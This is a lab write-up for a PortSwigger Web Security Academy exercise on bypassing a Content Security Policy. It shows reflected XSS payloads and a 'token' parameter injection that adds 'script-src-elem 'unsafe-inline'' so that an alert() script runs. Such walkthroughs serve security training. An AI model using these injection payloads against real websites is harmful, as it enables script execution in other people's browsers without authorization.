---
title: "XSS with CSP and Bypass Technique | PortSwigger"
description: >-
  XSS with CSP and Bypass Technique notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS with CSP and Bypass Technique

### Reflected XSS Protected by CSP, with CSP Bypass

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-CSP-bypass" %}

#### Lab Description

Cross-site reflected scripting protected by a Content Security Policy (CSP). The goal is to execute `alert()` by bypassing the CSP. The intended solution only works on Chrome.

#### Objective

Find a thoughtful XSS vector that bypasses the CSP and calls the `alert()` function.

Observations

* By injecting a `<script>` tag into the parameter, the tag appears in HTML but JavaScript does not run:/
Example injected: `'</h1><script>alert(0)</script>` — the tag is visible but blocked by the CSP.

```javascript
' </h1><script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/image (3060).png" alt=""><figcaption></figcaption></figure>

CSP allows only scripts from the same domain (`'self'`).

<figure><img src="../../.gitbook/assets/image (3061).png" alt=""><figcaption></figcaption></figure>

* The CSP report indicates that a  token  is expected (the `token` parameter appears related to the behaviour of the CSP).

<figure><img src="../../.gitbook/assets/image (3062).png" alt=""><figcaption></figcaption></figure>

* By adding `&token=test` to the URL, this parameter is interpreted by the application.

```
&token=test
```

<figure><img src="../../.gitbook/assets/image (3063).png" alt=""><figcaption></figcaption></figure>

It is possible to inject a CSP directive directly via the `token` parameter, for example:

```
&token=;script-src-elem 'unsafe-inline'
```

the Directive is taken into account

<figure><img src="../../.gitbook/assets/image (3064).png" alt=""><figcaption></figcaption></figure>

After forcing the addition of `script-src-elem 'unsafe-inline'`, the following injection allows JavaScript execution:

```javascript
<script>alert(0)</script>&token=;script-src-elem 'unsafe-inline'
```

<figure><img src="../../.gitbook/assets/image (3065).png" alt=""><figcaption></figcaption></figure>
